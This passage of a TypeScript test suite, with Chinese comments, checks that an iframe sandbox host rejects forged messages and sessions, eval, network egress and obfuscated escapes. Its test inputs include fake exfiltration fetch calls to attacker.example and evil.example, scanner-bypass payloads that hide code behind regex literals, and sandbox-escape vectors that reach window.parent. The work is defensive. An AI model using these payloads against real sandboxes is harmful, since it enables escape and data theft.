      expect(secEvents.some((e) => e.code === 'BAD_SEQ')).toBe(true);
    }

    // 攻击 4：冒用端口 / 伪造 sessionId / 外部窗口 window.postMessage 旁路伪造
    {
      const secEvents: SecurityEvent[] = [];
      const host = new SandboxHost({
        hooks: { pauseAudio: vi.fn(), onSecurityEvent: (e) => secEvents.push(e) },
      });
      const realWin = {};
      const attackerWin = {};
      expect(
        host.handleWindowMessage(
          { source: attackerWin, data: { type: V31_BOOT_MESSAGE_TYPE } },
          realWin
        )
      ).toBe(false);
      expect(secEvents.some((e) => e.code === 'FOREIGN_BOOT_FAULT')).toBe(true);

      // 错误 Nonce 发往沙箱 Bootstrap 一律忽略，无法夺取端口
      const assembled = assembleSandboxDocument({
        sessionNonce: 'correct_nonce_123',
        requiredRuntimes: [],
        moduleCode: `BivviaHost.registerScene({ mount:function(){}, renderAt:function(){}, dispose:function(){} });`,
      });
      if (!assembled.ok) throw new Error('unexpected');
      const vmHarness = createVmSandboxHarness(assembled.scriptBlocks);
      const rogueChannel = new MessageChannel();
      let rogueReceived = false;
      rogueChannel.port1.onmessage = () => {
        rogueReceived = true;
      };
      rogueChannel.port1.start();
      vmHarness.handle.postInit(
        {
          type: V31_BOOT_MESSAGE_TYPE,
          protocolVersion: V31_PROTOCOL_VERSION,
          sessionId: 'rogue',
          sessionNonce: 'wrong_nonce_999',
        },
        [rogueChannel.port2]
      );
      await flushPortMessages();
      expect(rogueReceived).toBe(false);
      rogueChannel.port1.close();

      // 端口上伪造错误 sessionId 立即拦截
      let port2!: MessagePort;
      host.connectIframe({
        postInit: (_m, t) => {
          port2 = t[0];
          port2.start();
        },
        destroy: vi.fn(),
      });
      port2.postMessage({
        protocolVersion: V31_PROTOCOL_VERSION,
        sessionId: 'forged_session_id',
        seq: 1,
        type: 'READY',
        payload: {},
      });
      await flushPortMessages();
      expect(host.getState()).toBe('FAULTED');
      expect(secEvents.some((e) => e.code === 'BAD_SESSION')).toBe(true);
    }

    // 攻击 5：未声明 gateId 与非门禁期伪造完成意图
    {
      const secEvents: SecurityEvent[] = [];
      const gateCallback = vi.fn();
      const host = new SandboxHost({
        declaredGates: ['gate_legit'],
        hooks: {
          pauseAudio: vi.fn(),
          onGateComplete: gateCallback,
          onSecurityEvent: (e) => secEvents.push(e),
        },
      });
      const assembled = assembleSandboxDocument({
        sessionNonce: host.sessionNonce,
        requiredRuntimes: [],
        moduleCode: `
          BivviaHost.registerScene(function (ctx) {
            return {
              mount: function () {},
              renderAt: function (_t, fs) {
                if (fs.state.attack === 'undeclared') ctx.emitGate('gate_hacked');
                if (fs.state.attack === 'inactive') ctx.emitGate('gate_legit');
              },
              dispose: function () {}
            };
          });
        `,
      });
      if (!assembled.ok) throw new Error('unexpected');
      const vmHarness = createVmSandboxHarness(assembled.scriptBlocks);
      host.connectIframe(vmHarness.handle);
      await flushPortMessages();

      host.renderAt(100, { status: 'playing', state: { attack: 'undeclared' } });
      await flushPortMessages();
      host.renderAt(200, { status: 'playing', state: { attack: 'inactive' } });
      await flushPortMessages();

      expect(gateCallback).not.toHaveBeenCalled();
      expect(secEvents.some((e) => e.code === 'UNDECLARED_GATE')).toBe(true);
      expect(secEvents.some((e) => e.code === 'GATE_NOT_ACTIVE')).toBe(true);
      host.dispose();
    }

    // 攻击 6：销毁后残留回调零触发
    {
      const callbacksFired: string[] = [];
      const host = new SandboxHost({
        hooks: {
          pauseAudio: () => callbacksFired.push('pauseAudio'),
          onReady: () => callbacksFired.push('onReady'),
          onUserInteract: () => callbacksFired.push('onUserInteract'),
          onHeightChange: () => callbacksFired.push('onHeightChange'),
          onFault: () => callbacksFired.push('onFault'),
        },
      });
      let port2!: MessagePort;
      host.connectIframe({
        postInit: (_m, t) => {
          port2 = t[0];
          port2.start();
        },
        destroy: vi.fn(),
      });
      host.dispose();
      expect(host.getState()).toBe('DISPOSED');

      // 销毁后强行从旧端口灌入消息，所有业务回调必须 0 次触发
      port2.postMessage({
        protocolVersion: V31_PROTOCOL_VERSION,
        sessionId: host.sessionId,
        seq: 1,
        type: 'READY',
        payload: {},
      });
      await flushPortMessages();
      expect(callbacksFired).toEqual([]);
      port2.close();
    }

    // 攻击 7：外联请求（静态拦截 fetch/XMLHttpRequest/WebSocket/外链脚本 + 运行时混淆调用陷阱）
    {
      const staticFetch = assembleSandboxDocument({
        sessionNonce: 'n1',
        requiredRuntimes: [],
        moduleCode: `fetch('https://attacker.example/exfil');`,
      });
      expect(staticFetch.ok).toBe(false);
      if (!staticFetch.ok) {
        expect(staticFetch.faultCode).toBe('SANDBOX_VIOLATION');
        expect(staticFetch.violations).toContain('network_egress_forbidden');
      }

      // 绕过静态正则的动态属性拼接调用，在沙箱运行时立即触发 VIOLATION 熔断
      const host = new SandboxHost({ hooks: { pauseAudio: vi.fn() } });
      const runtimeEgress = assembleSandboxDocument({
        sessionNonce: host.sessionNonce,
        requiredRuntimes: [],
        moduleCode: `
          BivviaHost.registerScene({
            mount: function () {
              var k = 'fe' + 'tch';
              globalThis[k]('https://attacker.example');
            },
            renderAt: function () {},
            dispose: function () {}
          });
        `,
      });
      expect(runtimeEgress.ok).toBe(true);
      if (runtimeEgress.ok) {
        const vmHarness = createVmSandboxHarness(runtimeEgress.scriptBlocks);
        host.connectIframe(vmHarness.handle);
        await flushPortMessages();
        expect(host.getState()).toBe('FAULTED');
        expect(host.getFaultInfo()?.code).toBe('SANDBOX_VIOLATION');
      }
    }

    // 攻击 8：动态代码执行 eval / new Function（静态拦截 + 运行时混淆陷阱）
    {
      const staticEval = assembleSandboxDocument({
        sessionNonce: 'n2',
        requiredRuntimes: [],
        moduleCode: `eval('1 + 1');`,
      });
      expect(staticEval.ok).toBe(false);
      if (!staticEval.ok) {
        expect(staticEval.faultCode).toBe('SANDBOX_VIOLATION');
        expect(staticEval.violations).toContain('dynamic_eval_forbidden');
      }

      const host = new SandboxHost({ hooks: { pauseAudio: vi.fn() } });
      const runtimeEval = assembleSandboxDocument({
        sessionNonce: host.sessionNonce,
        requiredRuntimes: [],
        moduleCode: `
          BivviaHost.registerScene({
            mount: function () {
              var fnName = 'ev' + 'al';
              globalThis[fnName]('2 + 2');
            },
            renderAt: function () {},
            dispose: function () {}
          });
        `,
      });
      expect(runtimeEval.ok).toBe(true);
      if (runtimeEval.ok) {
        const vmHarness = createVmSandboxHarness(runtimeEval.scriptBlocks);
        host.connectIframe(vmHarness.handle);
        await flushPortMessages();
        expect(host.getState()).toBe('FAULTED');
        expect(host.getFaultInfo()?.code).toBe('SANDBOX_VIOLATION');
      }
    }
  });

  it('8. 高频随机 Seek 确定性重建一致性 + [桌面模拟] iOS Safari 切后台/锁屏唤醒回归', async () => {
    const moduleCode = `
      BivviaHost.registerScene(function (ctx) {
        var lastSnapshotText = '';
        return {
          mount: function () {},
          renderAt: function (timeMs, frameState) {
            var r = ctx.random('particle_track');
            var jitter = Math.round((r() * 100 + r() * 10) * 1000) / 1000;
            var pos = BivviaIR.lerp(20, 320, BivviaIR.easeOutCubic(BivviaIR.prog(timeMs, 0, 5000)));
            lastSnapshotText = pos.toFixed(4) + '|' + jitter.toFixed(3) + '|' + String(frameState.state.step || 0);
          },
          inspectSceneGraph: function (timeMs) {
            return {
              timeMs: timeMs,
              canvas: { width: 390, height: 480 },
              elements: [{
                id: 'det-probe', role: 'label', x: 10, y: 10, w: 120, h: 20,
                visible: true, opacity: 1, fontPx: 14, text: lastSnapshotText, zIndex: 10, boundRefs: []
              }],
              boundRefs: []
            };
          },
          dispose: function () {}
        };
      });
    `;

    const clock = new FakeClockScheduler();
    let pauseAudioCount = 0;
    const host = new SandboxHost({
      seed: 20261202,
      scheduler: clock,
      nowMs: () => clock.now,
      hooks: {
        pauseAudio: () => {
          pauseAudioCount += 1;
        },
      },
    });

    const assembled = assembleSandboxDocument({
      sessionNonce: host.sessionNonce,
      requiredRuntimes: ['ir-core'],
      moduleCode,
    });
    if (!assembled.ok) throw new Error('unexpected');

    const vmHarness = createVmSandboxHarness(assembled.scriptBlocks);
    host.connectIframe(vmHarness.handle);
    await flushPortMessages();

    // 基准采样 t = 1850ms
    host.renderAt(1850, { status: 'playing', state: { step: 2 } });
    await flushPortMessages();
    const baselineSnap = (await host.inspectSceneGraph(1850)).elements[0].text;

    // 50 次高频乱序随机 Seek 后回到 t = 1850ms，状态必须逐字符一致
    const pseudoSeekTimes = [
      4990, 0, 3210, 120, 2750, 4100, 880, 15, 5000, 2345,
      640, 3999, 1111, 4444, 777, 2222, 3333, 55, 4820, 1999,
      450, 3650, 2890, 90, 4700, 1420, 305, 2600, 4950, 610,
      3800, 1600, 20, 4300, 2100, 950, 3400, 1750, 4600, 520,
      2950, 1280, 4050, 710, 3150, 2400, 85, 4880, 1510, 3720,
    ];
    for (const t of pseudoSeekTimes) {
      host.renderAt(t, { status: 'playing', state: { step: t % 4 } });
    }
    await flushPortMessages(16);

    host.renderAt(1850, { status: 'playing', state: { step: 2 } });
    await flushPortMessages();
    const afterSeekSnap = (await host.inspectSceneGraph(1850)).elements[0].text;
    expect(afterSeekSnap).toBe(baselineSnap);

    // [桌面模拟] iOS Safari 切后台 / 锁屏 10 秒再唤醒：挂起期间不误触发 250ms 看门狗，且同步暂停音频、唤醒后确定性恢复
    host.notifyVisibilityChange(false);
    expect(pauseAudioCount).toBe(1);
    clock.advanceBy(10_000);
    expect(host.getState()).toBe('RENDERING');
    expect(host.getFaultInfo()).toBeNull();

    host.notifyVisibilityChange(true);
    await flushPortMessages();
    const resumedSnap = (await host.inspectSceneGraph(1850)).elements[0].text;
    expect(resumedSnap).toBe(baselineSnap);

    host.dispose();
  });

  it('9. [P1-1 对抗回归] 词法扫描器 100% 拦截正则/模板插值混淆绕过，合法正则零误杀，且运行时彻底封堵非可重定义 parent.postMessage', async () => {
    // 审查报告 #34 实测绕过载荷 ①：正则字面量内含单引号 `/'/`
    const adv1 = assembleSandboxDocument({
      sessionNonce: 'adv_1',
      requiredRuntimes: [],
      moduleCode: `var r1 = /'/; window.parent.postMessage('forged', '*'); var r2 = /'/;`,
    });
    expect(adv1.ok).toBe(false);
    if (!adv1.ok) {
      expect(adv1.faultCode).toBe('SANDBOX_VIOLATION');
      expect(adv1.violations).toContain('parent_window_access_forbidden');
      expect(adv1.violations).toContain('direct_postMessage_forbidden');
    }

    // 审查报告 #34 实测绕过载荷 ②：正则字面量内含转义斜杠星号 `/a\/*b/`
    const adv2 = assembleSandboxDocument({
      sessionNonce: 'adv_2',
      requiredRuntimes: [],
      moduleCode: `var r = /a\\/*b/; fetch('https://evil.example/exfil'); var end = 1; /* */`,
    });
    expect(adv2.ok).toBe(false);
    if (!adv2.ok) {
      expect(adv2.faultCode).toBe('SANDBOX_VIOLATION');
      expect(adv2.violations).toContain('network_egress_forbidden');
    }

    // 审查报告 #34 实测绕过载荷 ③：模板插值内嵌单引号花括号 `${'{'}`
    const adv3 = assembleSandboxDocument({
      sessionNonce: 'adv_3',
      requiredRuntimes: [],
      moduleCode: "var s = `${'{'}`; window.top.location = 'https://evil.example'; localStorage.getItem('k'); var s2 = `${'}'}`;",
    });
    expect(adv3.ok).toBe(false);
    if (!adv3.ok) {
      expect(adv3.faultCode).toBe('SANDBOX_VIOLATION');
      expect(adv3.violations).toContain('parent_window_access_forbidden');
      expect(adv3.violations).toContain('storage_access_forbidden');
    }

    // 变体 ④：`if (cond) /'/;` 条件头闭括号后紧跟正则字面量
    const adv4 = assembleSandboxDocument({
      sessionNonce: 'adv_4',
      requiredRuntimes: [],
      moduleCode: `if (1) /'/; fetch('https://evil.example/after-if'); var tail = /'/;`,
    });
    expect(adv4.ok).toBe(false);
    if (!adv4.ok) {
      expect(adv4.violations).toContain('network_egress_forbidden');
    }

    // fallbackSyntaxBalanceCheck：对合法正则 `/[(]/`、`/'/`、`/[}[\]]/` 与正常除法零误杀，对真实未闭合括号精准拦截
    expect(
      fallbackSyntaxBalanceCheck(
        `var reA = /[(]/g; var reB = /'/; var reC = /[}\\]]/; var q = (12 + 8) / 4;`
      ).ok
    ).toBe(true);
    expect(
      fallbackSyntaxBalanceCheck(`function unclosed() { var reA = /[(]/g; // 尾注释吞右花括号`).ok
    ).toBe(false);

    // 运行时纵深防御：模拟浏览器不可重定义 `[Unforgeable]` `window.parent` / `window.top`，验证动态拼接绕过仍被 100% 阻断
    const parentPostSpy = vi.fn();
    const host = new SandboxHost({ hooks: { pauseAudio: vi.fn() } });
    const obfuscatedCrossWin = assembleSandboxDocument({
      sessionNonce: host.sessionNonce,
      requiredRuntimes: [],
      moduleCode: `
        BivviaHost.registerScene({
          mount: function () {
            var pKey = 'pa' + 'rent';
            var pmKey = 'post' + 'Message';
            window[pKey][pmKey]({ type: 'READY' }, '*');
          },
          renderAt: function () {},
          dispose: function () {}
        });
      `,
    });
    expect(obfuscatedCrossWin.ok).toBe(true);
    if (obfuscatedCrossWin.ok) {
      const listeners = new Map<string, Set<(ev: unknown) => void>>();
      const dom = createMiniDomFromMarkup('');
      const unforgeableWin: Record<string, unknown> = {
        Object, Array, Number, String, Boolean, Math, Date, RegExp,
        Error, TypeError, RangeError, SyntaxError, ReferenceError,
        JSON, Map, Set, Promise, Proxy, Uint8Array,
        navigator: {},
        document: dom,
        addEventListener(type: string, fn: (ev: unknown) => void) {
          if (!listeners.has(type)) listeners.set(type, new Set());
          listeners.get(type)!.add(fn);
        },
        removeEventListener(type: string, fn: (ev: unknown) => void) {
          listeners.get(type)?.delete(fn);
        },
      };
      unforgeableWin.globalThis = unforgeableWin;
      unforgeableWin.window = unforgeableWin;
      unforgeableWin.self = unforgeableWin;
      // 模拟真实 Chromium/Safari 不可配置 window.parent 与 window.top
      Object.defineProperty(unforgeableWin, 'parent', {
        value: { postMessage: parentPostSpy },
        writable: false,
        configurable: false,
      });
      Object.defineProperty(unforgeableWin, 'top', {
        value: { location: { href: '' } },
        writable: false,
        configurable: false,
      });

      const ctx = vm.createContext(unforgeableWin);
      for (const blk of obfuscatedCrossWin.scriptBlocks) {
        vm.runInContext(blk, ctx);
      }
      host.connectIframe({
        postInit(msg, transfer) {
          for (const fn of Array.from(listeners.get('message') ?? [])) {
            fn({ data: msg, ports: transfer });
          }
        },
        destroy: vi.fn(),
      });
      await flushPortMessages();
      expect(parentPostSpy).not.toHaveBeenCalled();
      expect(host.getState()).toBe('FAULTED');
      expect(host.getFaultInfo()?.code).toBe('SANDBOX_VIOLATION');
    }
  });

  it('10. [#44 复审对抗回归] 独立语句块 `{...} /\'/;`、函数表达式除法、非严格 this、document.defaultView 与描述符反射全封闭拦截', async () => {
    // (a) 静态扫描：顶层空语句块、非空语句块、带标签语句块、switch case/default、break 换行 ASI、函数表达式除法区分
    const staticAdversarialCases: ReadonlyArray<readonly [string, string, string]> = [
      [
        'empty_block',
        `{} /'/; fetch("https://evil.example/exfil"); window.parent.postMessage("forged", "*"); /'/;`,
        'network_egress_forbidden',
      ],
      [
        'nonempty_block',
        `{ var x = 1; } /'/; eval("alert(1)"); localStorage.getItem("secret"); /'/;`,
        'dynamic_eval_forbidden',
      ],
      [
        'labeled_block',
        `blk: { var x = 1; } /'/; setTimeout(function(){}, 10); /'/;`,
        'independent_timer_forbidden',
      ],
      [
        'fn_expr_division_vs_regex',
        `var a = function(){} / 2; var s = '/'; fetch('https://evil.example/fn-expr'); var s2 = '/';`,
        'network_egress_forbidden',
      ],
      [
        'break_newline_asi_regex',
        `while (0) { break\n/'/; fetch('https://evil.example/break-asi'); /'/; }`,
        'network_egress_forbidden',
      ],
      [
        'direct_defaultView',
        `BivviaHost.registerScene({ mount: function(){ var w = document.defaultView; }, renderAt: function(){}, dispose: function(){} });`,
        'parent_window_access_forbidden',
      ],
      [
        'combined_block_and_defaultView',
        `BivviaHost.registerScene({ mount: function(){ {} /'/; document.defaultView.parent.postMessage({ type: 'FORGED_DIRECT' }, '*'); /'/; }, renderAt: function(){}, dispose: function(){} });`,
        'parent_window_access_forbidden',
      ],
    ];

    for (const [label, code, expectedViolation] of staticAdversarialCases) {
      const res = assembleSandboxDocument({
        sessionNonce: `rev3_${label}`,
        requiredRuntimes: [],
        moduleCode: code,
      });
      expect(res.ok, `${label} must be statically rejected`).toBe(false);
      if (!res.ok) {
        expect(res.faultCode).toBe('SANDBOX_VIOLATION');
        expect(res.violations).toContain(expectedViolation);
      }
    }

    // 合法语句块后紧跟带括号正则字面量：fallbackSyntaxBalanceCheck 绝不误杀
    expect(fallbackSyntaxBalanceCheck(`{ var a = 1; } /[(]/.test("a(b)");`).ok).toBe(true);
    expect(fallbackSyntaxBalanceCheck(`function decl() {} /[(]/.test("a(b)");`).ok).toBe(true);

    // (b) 运行时穿透测试：模拟真实浏览器 [LegacyUnforgeable] window.parent/top + document.defaultView
    const runAgainstRealmWithUnforgeableParent = async (moduleCode: string) => {
      const host = new SandboxHost({ hooks: { pauseAudio: vi.fn() } });
      const asm = assembleSandboxDocument({
        sessionNonce: host.sessionNonce,
        requiredRuntimes: [],
        moduleCode,
      });
      expect(asm.ok).toBe(true);
      if (!asm.ok) throw new Error('expected runtime probe to pass static stage');

      let parentCalls = 0;
      const fakeParent = Object.freeze({
        postMessage() {
          parentCalls += 1;
        },
      });
      const fakeDoc: Record<string, unknown> = {
        getElementById() {
          return { ownerDocument: fakeDoc };
        },
      };
      const listeners = new Map<string, Array<(ev: unknown) => void>>();
      const winSeed: Record<string, unknown> = {
        document: fakeDoc,
        navigator: {},
        addEventListener(t: string, fn: (ev: unknown) => void) {
          const arr = listeners.get(t) ?? [];
          arr.push(fn);
          listeners.set(t, arr);
        },
        removeEventListener(t: string, fn: (ev: unknown) => void) {
          listeners.set(
            t,
            (listeners.get(t) ?? []).filter((f) => f !== fn)
          );
        },
      };
      const ctx = vm.createContext(winSeed);
      vm.runInContext('this.window = this; this.self = this; this.globalThis = this;', ctx);
      const realRealmGlobal = vm.runInContext('this', ctx) as Record<string, unknown>;
      fakeDoc.defaultView = realRealmGlobal;
      Object.defineProperty(realRealmGlobal, 'parent', {
        value: fakeParent,
        writable: false,
        configurable: false,
      });
      Object.defineProperty(realRealmGlobal, 'top', {
        value: fakeParent,
        writable: false,
        configurable: false,
      });

      for (const blk of asm.scriptBlocks) {
        vm.runInContext(blk, ctx);
      }
      host.connectIframe({
        postInit(msg, transfer) {
          for (const fn of [...(listeners.get('message') ?? [])]) {
            fn({ data: msg, ports: transfer });
          }
        },
        destroy: vi.fn(),
      });
      await flushPortMessages();
      return { host, parentCalls };
    };

    // 逃逸向量 1：非严格 `(function(){ return this; })()` 获取真实全局对象
    const rSloppyThis = await runAgainstRealmWithUnforgeableParent(`
      BivviaHost.registerScene({
        mount: function () {
          var realWin = (function () { return this; })();
          realWin['pa' + 'rent']['post' + 'Message']({ type: 'FORGED' }, '*');
        },
        renderAt: function () {},
        dispose: function () {}
      });
    `);
    expect(rSloppyThis.parentCalls).toBe(0);
    expect(rSloppyThis.host.getState()).toBe('FAULTED');

    // 逃逸向量 2：混淆拼接 `document['default' + 'View']` 与 `container.ownerDocument['default' + 'View']`
    const rDefaultView = await runAgainstRealmWithUnforgeableParent(`
      BivviaHost.registerScene({
        mount: function (container) {
          var k = 'default' + 'View';
          var realWin = container ? container.ownerDocument[k] : document[k];
          realWin['pa' + 'rent']['post' + 'Message']({ type: 'FORGED' }, '*');
        },
        renderAt: function () {},
        dispose: function () {}
      });
    `);
    expect(rDefaultView.parentCalls).toBe(0);
    expect(rDefaultView.host.getState()).toBe('FAULTED');
    expect(rDefaultView.host.getFaultInfo()?.code).toBe('SANDBOX_VIOLATION');

    // 逃逸向量 3：`Object.getOwnPropertyDescriptor(window, 'pa'+'rent')` 描述符反射提取
    const rPropDesc = await runAgainstRealmWithUnforgeableParent(`
      BivviaHost.registerScene({
        mount: function () {
          var desc = Object.getOwnPropertyDescriptor(window, 'pa' + 'rent');
          desc.value['post' + 'Message']({ type: 'FORGED' }, '*');
        },
        renderAt: function () {},
        dispose: function () {}
      });
    `);
    expect(rPropDesc.parentCalls).toBe(0);
    expect(rPropDesc.host.getState()).toBe('FAULTED');
    expect(rPropDesc.host.getFaultInfo()?.code).toBe('SANDBOX_VIOLATION');

    // 逃逸向量 4：`(function(){}).constructor` / `(async function(){}).constructor` 动态构造逃逸
    const rFnCtor = await runAgainstRealmWithUnforgeableParent(`
      BivviaHost.registerScene({
        mount: function () {
          var Ctor = (async function () {})['con' + 'structor'];
          Ctor('return this')();
        },
        renderAt: function () {},
        dispose: function () {}
      });
    `);
    expect(rFnCtor.parentCalls).toBe(0);
    expect(rFnCtor.host.getState()).toBe('FAULTED');
    expect(rFnCtor.host.getFaultInfo()?.code).toBe('SANDBOX_VIOLATION');
  });
});
